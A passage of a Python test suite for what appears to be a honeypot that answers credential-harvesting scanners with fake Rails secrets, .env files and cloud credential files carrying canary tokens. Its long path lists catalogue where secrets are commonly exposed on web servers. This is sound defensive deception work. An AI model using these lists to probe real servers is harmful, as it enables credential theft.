    ("/config/master.key", "rails-master-key"),
    ("/config/credentials.yml.enc", "rails-credentials-enc"),
    # Rails 6+ multi-environment credentials.
    ("/config/credentials/production.yml.enc", "rails-credentials-enc"),
    ("/config/credentials/staging.yml.enc", "rails-credentials-enc"),
    ("/config/credentials/development.yml.enc", "rails-credentials-enc"),
    ("/config/credentials/test.yml.enc", "rails-credentials-enc"),
    ("/config/credentials/production.key", "rails-master-key"),
    ("/config/credentials/staging.key", "rails-master-key"),
    # database.yml editor / backup / dialect variants.
    ("/config/database.yml.example", "rails-database-yml"),
    ("/config/database.yml.sample", "rails-database-yml"),
    ("/config/database.yml.dist", "rails-database-yml"),
    ("/config/database.yml.default", "rails-database-yml"),
    ("/config/database.yml.bak", "rails-database-yml"),
    ("/config/database.yml.old", "rails-database-yml"),
    ("/config/database.yml.save", "rails-database-yml"),
    ("/config/database.yml.orig", "rails-database-yml"),
    ("/config/database.yml.swp", "rails-database-yml"),
    ("/config/database.yml~", "rails-database-yml"),
    ("/config/database.yml.pgsql", "rails-database-yml"),
    ("/config/database.yml.postgres", "rails-database-yml"),
    ("/config/database.yml.postgresql", "rails-database-yml"),
    ("/config/database.yml.mysql", "rails-database-yml"),
    ("/config/database.yml.sqlite", "rails-database-yml"),
    ("/config/database.yml.sqlite3", "rails-database-yml"),
    ("/.config/database.yml.swp", "rails-database-yml"),
    # secrets.yml editor / backup variants.
    ("/config/secrets.yml.example", "rails-secrets-yml"),
    ("/config/secrets.yml.bak", "rails-secrets-yml"),
    ("/config/secrets.yml.backup", "rails-secrets-yml"),
    ("/config/secrets.yml~", "rails-secrets-yml"),
    ("/.config/secrets.yml.swp", "rails-secrets-yml"),
    # master.key backup variants.
    ("/config/master.key.bak", "rails-master-key"),
    ("/config/master.key.old", "rails-master-key"),
    ("/config/master.key.orig", "rails-master-key"),
    ("/config/master.key~", "rails-master-key"),
    # credentials.yml.enc backup variants.
    ("/config/credentials.yml.enc.bak", "rails-credentials-enc"),
    ("/config/credentials.yml.enc.old", "rails-credentials-enc"),
    ("/config/credentials.yml.enc~", "rails-credentials-enc"),
    # App-layout webroot-prefix variants (docker /app, /storage, etc.).
    ("/app/config/database.yml", "rails-database-yml"),
    ("/backend/config/database.yml", "rails-database-yml"),
    ("/backup/config/database.yml", "rails-database-yml"),
    ("/public/config/database.yml", "rails-database-yml"),
    ("/public_html/config/database.yml", "rails-database-yml"),
    ("/storage/config/database.yml", "rails-database-yml"),
    ("/www/config/database.yml", "rails-database-yml"),
    ("/htdocs/config/database.yml", "rails-database-yml"),
    ("/app/config/secrets.yml", "rails-secrets-yml"),
    ("/app/config/master.key", "rails-master-key"),
    ("/app/config/credentials.yml.enc", "rails-credentials-enc"),
    ("/backend/config/database.yml.bak", "rails-database-yml"),
    ("/app/config/database.yml~", "rails-database-yml"),
])
def test_rails_secrets_trap_dispatch(path, expected_trap):
    """Every Rails secret-file variant scanners walk must route to the
    correct dedicated renderer (not fold into the generic env-vault or
    tarpit). Group ownership: database.yml + siblings → rails-database-yml
    (with AWS canary in the `production.s3_bucket_*` slot); secrets.yml
    + siblings → rails-secrets-yml (with AWS canary in the `production.aws`
    block); master.key + per-env .key → rails-master-key (per-hit random
    32-hex, no canary slot); credentials.yml.enc + per-env .yml.enc →
    rails-credentials-enc (per-hit random GCM-shaped blob)."""
    trap = tbenv._TRAP_BY_PATH[path.lower()]
    assert trap.name == expected_trap, (
        f"{path!r} routes to {trap.name!r}; expected {expected_trap!r}"
    )


@pytest.mark.parametrize("path", [
    "/config/database.yml",
    "/config/database.yml.bak",
    "/config/database.yml~",
    "/config/secrets.yml",
    "/config/secrets.yml.backup",
    "/config/master.key",
    "/config/master.key.bak",
    "/config/credentials.yml.enc",
    "/config/credentials/production.yml.enc",
    "/config/credentials/production.key",
    "/app/config/database.yml",
    "/backend/config/database.yml.bak",
])
def test_rails_secrets_paths_do_not_match_tarpit(path):
    """Tarpit dispatch runs before CanaryTrap lookup. Any Rails secret
    variant that matched `is_tarpit_path` would drip junk bytes forever
    without embedding the AWS canary."""
    assert not tbenv.is_tarpit_path(path), (
        f"{path!r} matches is_tarpit_path — tarpit would shadow the "
        f"rails-* canary trap"
    )


def test_render_rails_database_yml_shape_and_per_hit_uniqueness():
    """Body must look like a real Rails `config/database.yml` — YAML
    with `default: &default` anchor and `development` / `test` /
    `production` blocks. AWS canary lands in the
    `production.s3_bucket_*` slot; DB passwords are per-hit random
    across the three environment blocks and across two consecutive
    renders."""
    body_1 = tbenv.render_rails_database_yml(FAKE_TRACEBIT).decode("utf-8")
    body_2 = tbenv.render_rails_database_yml(FAKE_TRACEBIT).decode("utf-8")
    for marker in (
        "default: &default",
        "adapter: postgresql",
        "development:\n",
        "test:\n",
        "production:\n",
        "  <<: *default",
        "  password: ",
        "s3_bucket_key_id: AKIAFAKEEXAMPLE01",
        "s3_bucket_secret: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
    ):
        assert marker in body_1, f"missing {marker!r} in database.yml render"
    # Every env's password differs (per-hit random).
    passwords = [line.strip() for line in body_1.splitlines() if line.strip().startswith("password:")]
    assert len(passwords) == 3
    assert len(set(passwords)) == 3, f"env passwords collide: {passwords}"
    # AWS canary present in both renders.
    assert "AKIAFAKEEXAMPLE01" in body_1
    assert "AKIAFAKEEXAMPLE01" in body_2
    # But two consecutive bodies differ — per-hit random fields prevent
    # a fixed cross-sensor fingerprint.
    assert body_1 != body_2


def test_render_rails_secrets_yml_shape_and_per_hit_uniqueness():
    """Body must look like a real Rails `config/secrets.yml` — YAML
    with `development` / `test` / `production` top-level keys and a
    `secret_key_base` under each. AWS canary lands in the
    `production.aws` block; secret_key_base values are per-hit random
    across environments and renders."""
    body_1 = tbenv.render_rails_secrets_yml(FAKE_TRACEBIT).decode("utf-8")
    body_2 = tbenv.render_rails_secrets_yml(FAKE_TRACEBIT).decode("utf-8")
    for marker in (
        "development:\n",
        "test:\n",
        "production:\n",
        "  secret_key_base: ",
        "  aws:\n",
        "    access_key_id: AKIAFAKEEXAMPLE01",
        "    secret_access_key: wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        "    region: us-east-1",
        "  smtp:\n",
    ):
        assert marker in body_1, f"missing {marker!r} in secrets.yml render"
    # Every env's secret_key_base differs (per-hit random).
    keys = [
        line.strip().split(": ", 1)[1]
        for line in body_1.splitlines()
        if line.strip().startswith("secret_key_base:")
    ]
    assert len(keys) == 3
    assert len(set(keys)) == 3, f"env secret_key_base collide: {keys}"
    # Each is 128 hex characters (secrets.token_hex(64)).
    for key in keys:
        assert len(key) == 128 and all(c in "0123456789abcdef" for c in key), (
            f"secret_key_base not 128-hex: {key!r}"
        )
    assert body_1 != body_2


def test_render_rails_master_key_shape_and_per_hit_uniqueness():
    """master.key is 32 lowercase hex chars + trailing newline. No
    canary slot to embed — the file is just an AES key. Two
    consecutive renders differ so the fleet isn't fingerprintable by
    a fixed literal."""
    body_1 = tbenv.render_rails_master_key(FAKE_TRACEBIT).decode("utf-8")
    body_2 = tbenv.render_rails_master_key(FAKE_TRACEBIT).decode("utf-8")
    assert body_1.endswith("\n")
    key_1 = body_1.rstrip("\n")
    key_2 = body_2.rstrip("\n")
    assert len(key_1) == 32, f"master.key should be 32 hex chars, got {len(key_1)}"
    assert all(c in "0123456789abcdef" for c in key_1), f"non-hex master.key: {key_1!r}"
    assert body_1 != body_2


def test_render_rails_credentials_enc_shape_and_per_hit_uniqueness():
    """credentials.yml.enc is
    `<base64_ciphertext>--<base64_iv>--<base64_auth_tag>` on one
    line (Rails 5.2+ ActiveSupport::MessageEncryptor GCM shape).
    Body itself is per-hit random bytes — no embedded canary since a
    harvester needs the matching master.key to decrypt (a separate
    probe). Two consecutive renders differ."""
    body_1 = tbenv.render_rails_credentials_enc(FAKE_TRACEBIT).decode("utf-8")
    body_2 = tbenv.render_rails_credentials_enc(FAKE_TRACEBIT).decode("utf-8")
    line = body_1.rstrip("\n")
    parts = line.split("--")
    assert len(parts) == 3, f"expected 3 `--`-separated base64 parts, got {len(parts)}: {line!r}"
    # Each part is valid base64.
    for part in parts:
        base64.b64decode(part, validate=True)
    # GCM IV is 12 bytes → 16 base64 chars; auth tag is 16 bytes → 24 base64 chars.
    assert len(base64.b64decode(parts[1])) == 12, "IV should be 12 bytes"
    assert len(base64.b64decode(parts[2])) == 16, "auth tag should be 16 bytes"
    assert body_1 != body_2


@pytest.mark.parametrize("path,needle", [
    # Rails database.yml renders — AWS canary in the production.s3_bucket_*
    # slot, DB creds per-hit random.
    ("/config/database.yml", b"default: &default"),
    ("/config/database.yml", b"s3_bucket_key_id: AKIAFAKEEXAMPLE01"),
    ("/config/database.yml.example", b"s3_bucket_key_id: AKIAFAKEEXAMPLE01"),
    ("/config/database.yml~", b"default: &default"),
    ("/app/config/database.yml", b"s3_bucket_key_id: AKIAFAKEEXAMPLE01"),
    ("/backend/config/database.yml.bak", b"s3_bucket_key_id: AKIAFAKEEXAMPLE01"),
    # Rails secrets.yml renders — AWS canary in the production.aws block.
    ("/config/secrets.yml", b"secret_key_base: "),
    ("/config/secrets.yml", b"    access_key_id: AKIAFAKEEXAMPLE01"),
    ("/config/secrets.yml.example", b"    access_key_id: AKIAFAKEEXAMPLE01"),
    ("/app/config/secrets.yml", b"    access_key_id: AKIAFAKEEXAMPLE01"),
])
def test_rails_secrets_render_via_dispatch(path, needle):
    """Verify the full path → CanaryTrap → renderer wiring for the
    Rails secrets family produces content that credential harvesters
    grep for. AWS canary + shape markers must be present on every
    variant."""
    trap = tbenv._TRAP_BY_PATH[path.lower()]
    body = trap.render(FAKE_TRACEBIT)
    assert needle in body, (
        f"{path!r} → {trap.name!r} render missing {needle!r}"
    )


@pytest.mark.parametrize("path", [
    # Regression: scanner-walkable variants on the gcp-credentials-json
    # family must NOT collide with the existing config-json trap that
    # claims bare `/credentials.json`. The new alias prefixes are only
    # `/api/`, `/private/`, `/backend/`, `/app/`, `/config/` — bare
    # `/credentials.json` stays with config-json.
    "/credentials.json",
])
def test_bare_credentials_json_routes_to_config_json(path):
    trap = tbenv._TRAP_BY_PATH[path.lower()]
    assert trap.name == "config-json", (
        f"{path!r} must remain on config-json, not gcp-credentials-json"
    )


@pytest.mark.parametrize("path", [
    # Webroot-prefix `.env*` cross-product additions. These were previously
    # silently captured by the tarpit (any leaf starting with `.env` hit
    # `is_tarpit_path`), which dripped junk bytes but never embedded the
    # canary the scanner was grepping for. Each entry below must dispatch
    # to the env-production trap so a scanner-dictionary walk lands on a
    # canary on first match.
    # Representative app-framework prefixes
    "/wp/.env", "/wordpress/.env", "/laravel/.env", "/symfony/.env",
    "/magento/.env", "/drupal/.env", "/joomla/.env", "/prestashop/.env",
    "/yii/.env", "/zend/.env", "/cakephp/.env", "/codeigniter/.env",
    # Reverse-proxy webroot conventions
    "/www/.env", "/web/.env", "/public/.env", "/public_html/.env",
    "/html/.env", "/site/.env", "/htdocs/.env",
    # Env tiers
    "/dev/.env", "/development/.env", "/prod/.env", "/production/.env",
    "/staging/.env", "/stage/.env", "/qa/.env", "/test/.env",
    "/uat/.env", "/preprod" if False else "/preview/.env",  # 'preprod' covered as a suffix on dev
    # Source/build tree
    "/src/.env", "/core/.env", "/build/.env", "/dist/.env",
    "/vendor/.env", "/lib/.env",
    # API + frontend frameworks
    "/api/.env", "/v1/.env", "/v2/.env", "/v3/.env", "/rest/.env",
    "/graphql/.env", "/next/.env", "/nuxt/.env", "/vue/.env",
    "/react/.env", "/angular/.env", "/svelte/.env", "/vite/.env",
    # Cloud / CI / orchestration
    "/aws/.env", "/azure/.env", "/gcp/.env", "/docker/.env",
    "/k8s/.env", "/kubernetes/.env", "/terraform/.env", "/ansible/.env",
    "/jenkins/.env", "/circleci/.env", "/github/.env", "/gitlab/.env",
    # DB sidecars
    "/mysql/.env", "/postgres/.env", "/mongodb/.env", "/redis/.env",
    "/elasticsearch/.env", "/rabbitmq/.env", "/kafka/.env",
    "/database/.env",
    # Admin/dashboard surfaces
    "/admin/.env", "/admin-panel/.env", "/administrator/.env",
    "/dashboard/.env", "/panel/.env", "/portal/.env", "/cms/.env",
    "/crm/.env", "/erp/.env", "/saas/.env", "/control-panel/.env",
    "/user-panel/.env", "/shop/.env", "/store/.env", "/shopify/.env",
    # Deep prefixes
    "/var/www/.env", "/var/www/html/.env", "/srv/.env",
    # Same prefix, common suffix variants — confirms the cross-product
    # covers both axes, not just the bare `.env`.
    "/wp/.env.production", "/wp/.env.local", "/wp/.env.bak",
    "/wp/.env.dev", "/wp/.env.staging", "/wp/.env.backup",
    "/wp/.env.remote", "/wp/.env_copy", "/wp/.env.swp", "/wp/.env~",
    "/wp/.env.yaml", "/wp/.env.yml", "/wp/.env.json", "/wp/.env.dist",
    "/wp/.env.uat", "/wp/.env.sample", "/wp/.env.preprod",
    "/wp/.env.stage", "/wp/.env1", "/wp/.env2",
    "/laravel/.env.production", "/laravel/.env.local",
    "/laravel/.env.bak", "/laravel/.env.backup",
    "/api/.env.production", "/api/.env.local", "/api/.env.bak",
    "/api/.env.staging", "/api/.env.dev",
    # Bare-dotfile suffix coverage gaps the original list missed
    "/.env.bak", "/.env.backup", "/.env.backup1", "/.env.backup2",
    "/.env.remote", "/.env.sample", "/.env.stage", "/.env.uat",
    "/.env.preprod", "/.env.swp", "/.env~", "/.env.dist",
    "/.env.yaml", "/.env.yml", "/.env.json", "/.env.txt",
    "/.env1", "/.env_copy",
    # Sloppy-commit `env.*` (no leading dot) variants
    "/env.old", "/env.save", "/env.backup",
    # Editor-scratch / rename-workflow variants that dictionaries walk
    # alongside the classic `.bak` / `.old` set.
    "/.env.toml", "/.env.tmp", "/.env.temp",
    "/.env.prev", "/.env.new", "/.env.copy", "/.env.template",
    "/.env.saved", "/.env.default",
    "/.env.old~", "/.env.save~", "/.env.bak~", "/.env.backup~",
    # Multi-tier `.local` overrides on each env-tier.
    "/.env.prod.local", "/.env.production.local",
    "/.env.live.local", "/.env.staging.local", "/.env.stage.local",
    "/.env.uat.local", "/.env.qa.local", "/.env.preprod.local",
    # Underscore-tier variants beyond the existing `_bak` / `_old` set.
    "/.env_prod", "/.env_dev", "/.env_backup",
    "/.env_prev", "/.env_default",
    # Same set under a webroot prefix (cross-product coverage).
    "/backend/.env.tmp", "/backend/.env.template",
    "/backend/.env.production.local", "/backend/.env_prod",
    "/api/.env.new", "/api/.env.copy", "/api/.env.staging.local",
    # New webroot prefixes hit by real scanners (grafana/kibana/strapi/
    # ghost/discourse/prometheus + compose/deployment/testing/bak/
    # archive/conf/php + docker-compose).
    "/grafana/.env", "/kibana/.env", "/strapi/.env", "/ghost/.env",
    "/discourse/.env", "/prometheus/.env",
    "/compose/.env", "/deployment/.env", "/testing/.env",
    "/bak/.env", "/archive/.env", "/conf/.env", "/php/.env",
    "/docker-compose/.env",
    # `/docker/compose/.env` — new deep-prefix (multi-segment) shape.
    "/docker/compose/.env", "/docker/compose/.env.production",
    "/docker/compose/.env.local",
    # Leading-dot dotdir prefixes (Group 8 — `/.docker/.env` etc.).
    "/.docker/.env", "/.docker/.env.production", "/.docker/.env.local",
    "/.config/.env", "/.local/.env",
    # CMS plugin/theme/module trees — flat + WordPress deep layout.
    # Broad crawler dictionaries walk `/plugins/.env`, `/themes/.env`,
    # `/wp-content/plugins/.env`, and the plugin-tree suffix expansion.
    "/plugins/.env", "/plugins/.env.production", "/plugins/.env.local",
    "/plugins/.env.bak", "/plugins/.env.backup",
    "/themes/.env", "/themes/.env.production", "/themes/.env.local",
    "/modules/.env", "/modules/.env.production",
    "/wp-content/plugins/.env", "/wp-content/plugins/.env.production",
    "/wp-content/plugins/.env.bak", "/wp-content/plugins/.env.local",
    "/wp-content/themes/.env", "/wp-content/themes/.env.production",
    "/wp-content/mu-plugins/.env", "/wp-content/mu-plugins/.env.local",
    # Node.js dependency-tree — dictionaries walk `/node_modules/.env*`
    # alongside the flat and framework-prefixed variants (real projects
    # sometimes commit an `.env` there by accident, so the shape has
    # legitimate scanner demand).
    "/node_modules/.env", "/node_modules/.env.prod",
    "/node_modules/.env.production", "/node_modules/.env.local",
    "/node_modules/.env.bak",
])
def test_env_prefix_paths_dispatch_to_env_production(path):
    trap = tbenv._TRAP_BY_PATH.get(path.lower())
    assert trap is not None and trap.name == "env-production", (
        f"{path!r} should dispatch to env-production, got {trap and trap.name!r}"
    )


def test_env_prefix_paths_do_not_clobber_mail_service_env():
    # Mail-service prefixes (sendgrid/postmark/mailjet/brevo/mailgun/
    # mailing/mail/mailserver) must stay routed to the dedicated
    # mail-service-env trap — not silently overwritten by the env-prefix
    # cross-product. Regression for the trap-table ordering invariant.
    for prefix in ("sendgrid", "postmark", "mailjet", "brevo", "mailgun",
                   "mailing", "mail", "mailserver"):
        trap = tbenv._TRAP_BY_PATH.get(f"/{prefix}/.env")
        assert trap is not None and trap.name == "mail-service-env", (
            f"/{prefix}/.env should be mail-service-env, got {trap and trap.name!r}"
        )


def test_env_prefix_paths_skip_bare_dot_env():
    # Bare `/.env` is owned by the dedicated `_send_env` handler upstream
    # of canary-trap dispatch — the env-production trap must not claim it
    # or the dispatch order breaks.
    assert "/.env" not in tbenv._TRAP_BY_PATH


def test_env_production_paths_unique():
    # The generator should dedupe — defensive against future overlap
    # between bare-dotfile, prefix, and `env.*` loops.
    paths = tbenv._env_production_paths()
    assert len(paths) == len(set(paths)), "env-production paths should be unique"


@pytest.mark.parametrize("path", [
    # Bare-webroot no-leading-dot env variants
    "/env.production", "/env.prod", "/env.live", "/env.local", "/env.dev",
    "/env.staging", "/env.php", "/env.example", "/env.sample",
    # `<prefix>/env<suffix>` — no leading dot cross-product
    "/storage/env", "/storage/env.production", "/storage/env.php",
    "/storage/env.txt", "/storage/env.local", "/storage/env.staging",
    "/app/env", "/app/env.production", "/app/env.php", "/app/env.dev",
    "/backend/env.production", "/api/env.php", "/config/env",
    # `<prefix>/<name>.env` — credential-tier bare-name env dictionaries
    "/secret.env", "/keys.env", "/prod.env", "/dev.env", "/staging.env",
    "/backup.env", "/credentials.env",
    "/storage/secret.env", "/storage/keys.env", "/storage/prod.env",
    "/storage/dev.env", "/storage/staging.env", "/storage/backup.env",
    "/app/secret.env", "/app/keys.env", "/app/prod.env",
    "/app/dev.env", "/app/staging.env",
    # Deep-bare-env variants — `<prefix>/<subdir>/env`
    "/storage/config/env", "/storage/api/env", "/storage/backup/env",
    "/app/config/env", "/app/api/env", "/app/backup/env",
    "/api/env", "/backup/env",
])
def test_env_no_dot_and_leaf_env_dispatch_to_env_production(path):
    trap = tbenv._TRAP_BY_PATH.get(path.lower())
    assert trap is not None and trap.name == "env-production", (
        f"{path!r} should dispatch to env-production, got {trap and trap.name!r}"
    )


def test_env_production_does_not_claim_bare_env():
    # Bare `/env` is the Spring Boot Actuator endpoint, owned by
    # `actuator-env`. env-production's no-leading-dot Group 5 must skip
    # the empty-suffix variant or actuator-env is silently shadowed.
    trap = tbenv._TRAP_BY_PATH.get("/env")
    assert trap is not None and trap.name == "actuator-env", (
        f"/env should stay routed to actuator-env, got {trap and trap.name!r}"
    )


@pytest.mark.parametrize("path,expected_trap", [
    # AWS credentials-file — app-layout prefixed variants
    ("/storage/.aws/credentials", "aws-credentials-file"),
    ("/app/.aws/credentials", "aws-credentials-file"),
    ("/backend/.aws/credentials", "aws-credentials-file"),
    ("/public/.aws/credentials", "aws-credentials-file"),
    ("/www/.aws/credentials", "aws-credentials-file"),
    ("/htdocs/.aws/credentials", "aws-credentials-file"),
    # AWS config-file
    ("/storage/.aws/config", "aws-config-file"),
    ("/app/.aws/config", "aws-config-file"),
    # s3cfg / passwd-s3fs
    ("/storage/.s3cfg", "s3cfg"),
    ("/app/.s3cfg", "s3cfg"),
    ("/storage/.passwd-s3fs", "passwd-s3fs"),
    # netrc / _netrc
    ("/storage/.netrc", "netrc"),
    ("/storage/_netrc", "netrc"),
    ("/app/.netrc", "netrc"),
    ("/app/_netrc", "netrc"),
    # git-credentials
    ("/storage/.git-credentials", "git-credentials"),
    ("/app/.git-credentials", "git-credentials"),
    # gcp-credentials-json — no-extension bare-dotdir + app-layout
    ("/.gcp/credentials", "gcp-credentials-json"),
    ("/root/.gcp/credentials", "gcp-credentials-json"),
    ("/storage/.gcp/credentials", "gcp-credentials-json"),
    ("/app/.gcp/credentials", "gcp-credentials-json"),
    ("/storage/.gcp/credentials.json", "gcp-credentials-json"),
    ("/app/.gcp/credentials.json", "gcp-credentials-json"),
    # azure-credentials-file — non-canonical dotdir credential file
    ("/.azure/credentials", "azure-credentials-file"),
    ("/root/.azure/credentials", "azure-credentials-file"),
    ("/storage/.azure/credentials", "azure-credentials-file"),
    ("/app/.azure/credentials", "azure-credentials-file"),
    ("/backend/.azure/credentials", "azure-credentials-file"),
])
def test_app_layout_credential_prefix_variants(path, expected_trap):
    trap = tbenv._TRAP_BY_PATH.get(path.lower())
    assert trap is not None and trap.name == expected_trap, (
        f"{path!r} should dispatch to {expected_trap}, got {trap and trap.name!r}"
    )


# Home-directory credential spellings. The dredging sweeps enumerate a
# whole set of account names and ask for the same credential file under
# each, so every canonical below must be answered under every home in
# `_CRED_HOME_DIRS` — answering a proper subset is the split that makes
# the host separable from a real filesystem.
@pytest.mark.parametrize("canonical,expected_trap", [
    (".aws/credentials", "aws-credentials-file"),
    (".aws/config", "aws-config-file"),
    (".azure/credentials", "azure-credentials-file"),
    (".azure/accesstokens.json", "azure-cli-access-tokens"),
    (".azure/msal_token_cache.json", "azure-cli-msal-cache"),
    (".config/gcloud/application_default_credentials.json", "firebase-json"),
])
def test_home_dir_credential_variants_are_complete(canonical, expected_trap):
    missing = []
    for home in tbenv._CRED_HOME_DIRS:
        path = f"{home}/{canonical}"
        trap = tbenv._TRAP_BY_PATH.get(path.lower())
        if trap is None or trap.name != expected_trap:
            missing.append((path, trap and trap.name))
    assert not missing, (
        f"{canonical} not answered uniformly across _CRED_HOME_DIRS: {missing}"
    )


@pytest.mark.parametrize("user", [
    # CI/CD orchestrator and managed-notebook accounts. These carry the
    # data-plane and managed-inference entitlements that make a
    # harvested key worth spending, so they are the ones worth being
    # certain about rather than leaving to the generic list.
    "jenkins", "jovyan", "sagemaker-user", "airflow", "glue_user",
    "hadoop", "github-runner", "gitlab-runner", "circleci", "ssm-user",
    "azureuser", "cloud-user",
])
def test_orchestrator_and_notebook_home_dirs_answer_cloud_creds(user):
    for canonical, expected in (
        (".aws/credentials", "aws-credentials-file"),
        (".azure/credentials", "azure-credentials-file"),
    ):
        trap = tbenv._TRAP_BY_PATH.get(f"/home/{user}/{canonical}")
        assert trap is not None and trap.name == expected, (
            f"/home/{user}/{canonical} should dispatch to {expected}, "
            f"got {trap and trap.name!r}"
        )


@pytest.mark.parametrize("path", [
    # Undotted / flattened gcloud ADC spellings — the fallback a
    # harvester emits when it cannot place the real `~/.config/gcloud/`.
    "/gcloud/application_default_credentials.json",
    "/gcloud/credentials.json",
    "/gcloud.json",
])
def test_undotted_gcloud_adc_spellings_answer(path):
    trap = tbenv._TRAP_BY_PATH.get(path)
    assert trap is not None and trap.name == "firebase-json", (
        f"{path!r} should dispatch to firebase-json, got {trap and trap.name!r}"
    )


def test_home_dir_cred_variants_reach_the_vite_fs_surface():
    # `/@fs/<abs-path>` resolves through the same trap table, so a home
    # directory added to the table must be readable through the
    # dev-server read primitive too, without being listed twice.
    for user in ("jenkins", "jovyan", "sagemaker-user"):
        target = tbenv.resolve_fs_read(f"/@fs/home/{user}/.aws/credentials")
        assert target.trap is not None, (
            f"/@fs/home/{user}/.aws/credentials should resolve to a trap"
        )
        assert target.trap.name == "aws-credentials-file"


def test_azure_credentials_ini_shape_and_canary():
    # Render the azure-credentials-file trap directly and confirm the
    # embedded AWS canary secret lands in the client_secret slot
    # (byte-grep harvesters looking for AWS secret-access-key bytes
    # pick up the alert regardless of the surrounding field label).
    trap = tbenv._TRAP_BY_PATH["/.azure/credentials"]
    body = trap.render(FAKE_TRACEBIT)
    assert b"[default]" in body
    assert b"tenant_id" in body
    assert b"client_id" in body
    assert b"client_secret = " in body
    aws_secret = FAKE_TRACEBIT["aws"]["awsSecretAccessKey"].encode("ascii")
    assert aws_secret in body


def test_azure_credentials_ini_per_hit_uniqueness():
    # Every rendered response must produce a fresh tenant_id / client_id /
    # subscription_id triple — otherwise the entire fleet ships one
    # identity and every canary'd IP looks like the same tenant.
    trap = tbenv._TRAP_BY_PATH["/.azure/credentials"]
    a = trap.render(FAKE_TRACEBIT)
    b = trap.render(FAKE_TRACEBIT)
    # Extract the UUID after "tenant_id = "
    def _extract(field, blob):
        line = next(l for l in blob.decode().splitlines() if l.startswith(field + " "))
        return line.split("= ", 1)[1]
    for field in ("tenant_id", "client_id", "subscription_id"):
        assert _extract(field, a) != _extract(field, b), (
            f"{field} must be per-hit unique"
        )


@pytest.mark.parametrize("path", [
    "/.git/config.bak", "/.git/config.old", "/.git/config.local",
    "/.git/config.orig", "/.git/config.orig.bak", "/.git/config.bak.bak",
    "/.git/config.save", "/.git/config.swp", "/.git/config~",
    "/.git/config.personal", "/.git/config.work", "/.git/config.user",
    "/.git/credentials.bak", "/.git/credentials.old",
    "/.git/credentials.local", "/.git/credentials~",
])
def test_fake_git_config_and_credentials_aliases_populated(path):
    # These aliases exist so scanner dictionaries walking .bak/.old/
    # .local/~ variants of `/.git/config` and `/.git/credentials` land
    # on a canary'd response instead of a fake-git-miss 404.
    files, _meta = tbenv._build_fake_repo("db_password: hunter2\n", FAKE_TRACEBIT)
    assert path in files, f"{path} should be aliased in the fake-git tree"
    if path.startswith("/.git/config"):
        assert files[path] == files["/.git/config"], (
            f"{path} should mirror /.git/config exactly"
        )
    else:
        assert files[path] == files["/.git/credentials"], (
            f"{path} should mirror /.git/credentials exactly"
        )


@pytest.mark.asyncio
async def test_get_or_issue_canary_coalesces_concurrent_requests(monkeypatch):
    """Concurrent requests for the same (IP, types) tuple must share one
    upstream issuance — without single-flight, a burst of N parallel hits
    from one scanner trips the canary API rate limit and most responses
    come back as 502 errors.
    """
    monkeypatch.setattr(tbenv, "_CANARY_CACHE", {})
    monkeypatch.setattr(tbenv, "_CANARY_INFLIGHT", {})
    monkeypatch.setattr(tbenv, "_CANARY_LOCK", None)

    issue_calls = 0

    async def _slow_issue(*a, **kw):
        nonlocal issue_calls
        issue_calls += 1
        await asyncio.sleep(0.05)
        return {"aws": {"awsAccessKeyId": f"AKIAFAKE{issue_calls:04d}"}}

    monkeypatch.setattr(tbenv, "issue_credentials", _slow_issue)

    results = await asyncio.gather(*[
        tbenv._get_or_issue_canary(
            ("aws",), "10.0.0.1", f"req-{i}", "host", "ua", "/p", "https",
        )
        for i in range(20)
    ])
    # Exactly one upstream call, regardless of fan-out.
    assert issue_calls == 1, f"expected 1 issue, got {issue_calls}"
    # Every concurrent waiter got the same canary back.
    assert all(r == results[0] for r in results)
    assert results[0] is not None


@pytest.mark.asyncio
async def test_get_or_issue_canary_clears_inflight_on_error(monkeypatch):
    """A failed issuance must clear `_CANARY_INFLIGHT` so the next request
    re-tries rather than hanging forever on a stale future.
    """
    monkeypatch.setattr(tbenv, "_CANARY_CACHE", {})
    monkeypatch.setattr(tbenv, "_CANARY_INFLIGHT", {})
    monkeypatch.setattr(tbenv, "_CANARY_LOCK", None)

    call_n = 0

    async def _flaky_issue(*a, **kw):
        nonlocal call_n
        call_n += 1
        if call_n == 1:
            raise aiohttp.ClientError("simulated rate limit")
        return {"aws": {"awsAccessKeyId": "AKIAFAKERECOVER"}}

    monkeypatch.setattr(tbenv, "issue_credentials", _flaky_issue)

    first = await tbenv._get_or_issue_canary(
        ("aws",), "10.0.0.2", "req-1", "host", "ua", "/p", "https",
    )
    assert first is None
    assert not tbenv._CANARY_INFLIGHT, (
        "in-flight future should be cleared after failure"
    )

    # Second request, fresh, should succeed and populate the cache.
    second = await tbenv._get_or_issue_canary(
        ("aws",), "10.0.0.2", "req-2", "host", "ua", "/p", "https",
    )
    assert second is not None
    assert second["aws"]["awsAccessKeyId"] == "AKIAFAKERECOVER"


@pytest.mark.asyncio
async def test_fake_git_get_or_build_coalesces_concurrent_requests(monkeypatch):
    """Same single-flight contract as `_get_or_issue_canary` — a burst of
    `<prefix>/.git/config` probes from one scanner IP must collapse to one
    upstream issuance, not N parallel 502s.
    """
    monkeypatch.setattr(tbenv, "_FAKE_GIT_CACHE", {})
    monkeypatch.setattr(tbenv, "_FAKE_GIT_INFLIGHT", {})
    monkeypatch.setattr(tbenv, "_FAKE_GIT_LOCK", None)

    issue_calls = 0

    async def _slow_issue(*a, **kw):
        nonlocal issue_calls
        issue_calls += 1
        await asyncio.sleep(0.05)
        return {
            "aws": {
                "awsAccessKeyId": f"AKIAFAKE{issue_calls:04d}",
                "awsSecretAccessKey": "fakeSecret",
                "awsSessionToken": "fakeToken",
            },
        }

    monkeypatch.setattr(tbenv, "issue_credentials", _slow_issue)

    results = await asyncio.gather(*[
        tbenv._fake_git_get_or_build(
            "10.0.0.3", f"req-{i}", "host", "ua", "/.git/config", "https",
        )
        for i in range(10)
    ])
    assert issue_calls == 1, f"expected 1 issue, got {issue_calls}"
    # All callers see the same files dict (object identity, since they
    # share the in-flight Future's result).
    first_files, first_meta = results[0]
    for files, meta in results[1:]:
        assert files is first_files
        assert meta is first_meta


def test_default_canary_types_includes_gitlab_username_password():
    # /.env bare handler uses CANARY_TYPES when the caller doesn't pass an
    # explicit list. Default should request both aws (fires globally via
    # STS) and gitlab-username-password (fires against the Tracebit-hosted
    # gitlab URL, which format_env_payload emits alongside the creds).
    # Previously default was just ["aws"], which is why the canary dashboard
    # showed ~99% AWS even though the other types cost nothing extra to request.
    import importlib
    module = importlib.reload(tbenv)
    try:
